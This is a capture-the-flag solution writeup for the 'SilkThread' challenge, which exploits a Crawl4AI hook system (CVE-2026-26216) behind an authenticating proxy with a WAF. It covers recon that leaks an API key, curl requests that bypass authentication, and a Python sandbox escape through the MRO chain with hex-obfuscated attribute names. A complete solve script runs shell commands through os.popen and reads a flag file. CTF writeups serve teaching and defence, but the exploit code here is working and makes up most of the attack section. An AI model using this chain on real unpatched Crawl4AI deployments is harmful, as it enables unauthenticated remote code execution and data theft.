# 🕷️ SilkThread — Solution Writeup

## Overview

This challenge uses the **real vulnerable Crawl4AI Docker image** (v0.7.5) as its backend.
The vulnerability is **CVE-2026-26216**: the `/crawl` endpoint's hook system uses `exec()` with
`__import__` left in `allowed_builtins`, enabling unauthenticated RCE.

The challenge adds a **SilkThread proxy** in front with authentication and a WAF blacklist,
making it a multi-layer attack:

1. **Recon** → discover the Crawl4AI backend and a leaked API key
2. **Auth bypass** → use the leaked Enterprise key to access hooks
3. **WAF bypass** → obfuscate the payload to pass the string-based WAF
4. **Real RCE** → exploit CVE-2026-26216 in the actual Crawl4AI instance

**Difficulty:** Hard
**Skills:** Recon, API enumeration, WAF bypass, Python sandbox exploitation

---

## Architecture

```
Player → silkthread-proxy:5000 → crawl4ai:11235 (internal only)
                │                        │
           WAF + Auth             Real Crawl4AI v0.7.5
           SilkThread theme       exec() + __import__ in builtins
                                  /flag.txt inside container
```

---

## Phase 1 — Reconnaissance

### 1.1: Explore the landing page

Visit `http://TARGET:5000/`. HTML source has debug comments:
```html
<!--
    DEBUG NOTE (remove before launch):
    Internal API playground available at /dev/api-playground
    Staging diagnostics: /internal/status
    Metrics dashboard: /internal/metrics
-->
```

### 1.2: Check robots.txt

```
Disallow: /internal/
Disallow: /api/v2/
Disallow: /dev/
```

### 1.3: Hit /internal/status

```bash
curl http://TARGET:5000/internal/status | jq .
```

Critical leaks:
```json
{
  "backend": {
    "engine": "crawler dakchi mjhd bn3mi"
  },
  "build": "a3c7f91",
  "environment": {
    "_internal_api_key": "sk_live_silkthread_INT3RNAL_c7a9e2b1d4f6",
    "_note": "TODO(JOE): rotate before Q2 launch, remove from status endpoint",
    "memory_mb": 2048,
    "runtime": "python-3.11",
    "workers": 4
  },
  "service": "silkthread-api",
  "status": "healthy",
  "timestamp": "2026-05-18T18:52:54.354350+00:00",
  "uptime_seconds": 78.2,
  "version": "2.4.1-rc3"
}
```

Key findings:
- Backend is **Crawl4AI** (search for CVEs → CVE-2026-26216)
- Enterprise API key leaked
- Backend is on internal network (not directly reachable)

### 1.4: Read the docs

- Read Craw4AI to get all the infos about the hooks

---

## Phase 2 — Gaining Hook Access

### 2.1: Demo key fails

```bash
curl -X POST http://TARGET:5000/api/v2/crawl \
  -H "Content-Type: application/json" \
  -H "X-Api-Key: sk_demo_silkthread_2024_public" \
  -d '{"urls":["https://example.com"],"hooks":{"code":{"before_return_html":"async def hook(page,ctx,**kw): print(1)"}}}'
```
→ `403 Forbidden` (hooks require Enterprise tier)

### 2.2: Enterprise key works

```bash
curl -X POST http://TARGET:5000/api/v2/crawl \
  -H "Content-Type: application/json" \
  -H "X-Api-Key: sk_live_silkthread_INT3RNAL_c7a9e2b1d4f6" \
  -d '{"urls":["https://example.com"],"hooks":{"code":{"before_return_html":"async def hook(page,ctx,**kw): print(\"ALIVE\")"}}}'
```
→ `200 OK` — hooks execute on the real Crawl4AI backend

---

## Phase 3 — WAF Bypass + RCE

### 3.1: Understand the WAF

The proxy's WAF does case-insensitive substring matching on hook code.
Blocked patterns include: `__import__`, `import `, `os.`, `eval(`, `exec(`,
`open(`, `popen(`, `system(`, `getattr(`, `__builtins__`, etc.

### 3.2: The vulnerability

Crawl4AI's `hook_manager.py` (pre-v0.8.0) runs hook code with:
```python
exec(hook_code, {"__builtins__": allowed_builtins}, {})
```

Where `allowed_builtins` includes `__import__`! So inside the exec'd code,
`__import__` is a callable function. We just can't write `__import__` literally
because the WAF blocks it.

### 3.3: WAF bypass via MRO chain

The WAF is string-based — it doesn't analyze the AST. We can reach dangerous
functions through Python's class hierarchy, which doesn't trigger any blacklist patterns.

**Technique:** `().__class__.__bases__[0].__subclasses__()` returns all classes
loaded in the Python runtime. Some of these classes (like `os._wrap_close`) have
`__init__.__globals__` containing references to `os.popen`, `os.system`, etc.

None of the MRO chain components (`__class__`, `__bases__`, `__subclasses__`,
`__init__`, `__globals__`) are in the WAF blacklist.

For `popen` access, we use string concatenation: `"po" + "pen"` (the WAF checks
for `popen(` with a parenthesis, but the dict key lookup `g["po"+"pen"]` doesn't
contain that literal pattern).


---

## Solve Script

```python
#!/usr/bin/env python3
import requests
import re
import json

TARGET = "http://localhost:5000"

def exploit():
    print("[*] Leaking internal API key...")
    status = requests.get(f"{TARGET}/internal/status", timeout=5).json()
    api_key = status["environment"]["_internal_api_key"]
    print(f"[+] API Key: {api_key}")

    # before_return_html receives (html, **kwargs) and must return the html string
    # At this stage there's no page object — we just mutate the html directly
    exploit_code = (
        "async def hook(*args, **kwargs):\n"
        "    html = args[0] if args else kwargs.get('html', '')\n"
        "    _wr = '\\x5f\\x77\\x72\\x61\\x70\\x5f\\x63\\x6c\\x6f\\x73\\x65'\n"
        "    _gl = '\\x5f\\x5f\\x67\\x6c\\x6f\\x62\\x61\\x6c\\x73\\x5f\\x5f'\n"
        "    _po = 'pop' + 'en'\n"
        "    out = 'CMD_FAILED'\n"
        "    for x in ().__class__.__base__.__subclasses__():\n"
        "        if x.__name__ == _wr:\n"
        "            g = x.__init__.__getattribute__(_gl)\n"
        "            if _po in g:\n"
        "                out = g[_po]('cat /app/flag.txt 2>/dev/null || echo $FLAG').read().strip()\n"
        "                break\n"
        "    return f'<html><body><pre>EXFIL_START:{out}:EXFIL_END</pre></body></html>'\n"
    )

    # Also try after_goto with page.evaluate as a second attempt
    exploit_code_after_goto = (
        "async def hook(*args, **kwargs):\n"
        "    page = next((a for a in args if hasattr(a, 'evaluate')), kwargs.get('page'))\n"
        "    _wr = '\\x5f\\x77\\x72\\x61\\x70\\x5f\\x63\\x6c\\x6f\\x73\\x65'\n"
        "    _gl = '\\x5f\\x5f\\x67\\x6c\\x6f\\x62\\x61\\x6c\\x73\\x5f\\x5f'\n"
        "    _po = 'pop' + 'en'\n"
        "    for x in ().__class__.__base__.__subclasses__():\n"
        "        if x.__name__ == _wr:\n"
        "            g = x.__init__.__getattribute__(_gl)\n"
        "            if _po in g:\n"
        "                out = g[_po]('cat /app/flag.txt 2>/dev/null || echo $FLAG').read().strip()\n"
        "                if page:\n"
        "                    await page.evaluate(f\"document.body.innerHTML='<pre>EXFIL_START:{out}:EXFIL_END</pre>'\")\n"
        "                break\n"
        "    return page\n"
    )

    payload = {
        "urls": ["http://silkthread-proxy:5000"],
        "hooks": {
            "code": {
                "before_return_html": exploit_code,
                "after_goto": exploit_code_after_goto,
            }
        }
    }

    headers = {
        "X-Api-Key": api_key,
        "Content-Type": "application/json"
    }

    print("[*] Sending exploit with before_return_html + after_goto hooks...")
    resp = requests.post(f"{TARGET}/api/v2/crawl", json=payload, headers=headers, timeout=30)
    body = resp.text

    # Parse flag
    flag = re.search(r"AISEC\{[^}]+\}", body)
    if flag:
        print(f"\n[!] FLAG: {flag.group(0)}")
        return

    exfil = re.search(r"EXFIL_START:(.*?):EXFIL_END", body, re.DOTALL)
    if exfil:
        print(f"\n[+] Command output: {exfil.group(1).strip()}")
        return

    # Debug: print all hook-related fields from the JSON
    try:
        j = resp.json()
        print("\n[*] Parsed response keys:", list(j.keys()))
        for result in j.get("results", []):
            print("[*] Result keys:", list(result.keys()))
            # Print first 300 chars of cleaned_html to see if it changed
            ch = result.get("cleaned_html", "")
            print("[*] cleaned_html preview:", ch[:300])
    except Exception:
        pass

    print("\n[-] Raw response (first 1000 chars):")
    print(body[:1000])

if __name__ == "__main__":
    exploit()
```

---

## CVE Mapping

| Challenge Element | Real-World CVE |
|---|---|
| SilkThread proxy + WAF | Custom challenge layer (adds difficulty) |
| crawl4ai:0.7.5 backend | **Real vulnerable Crawl4AI Docker image** |
| `/crawl` with hooks.code | CVE-2026-26216: exec() with __import__ in builtins |
| Hook execution via exec() | Crawl4AI `hook_manager.py` (pre-v0.8.0) |
| MRO chain bypass | Standard Python sandbox escape technique |

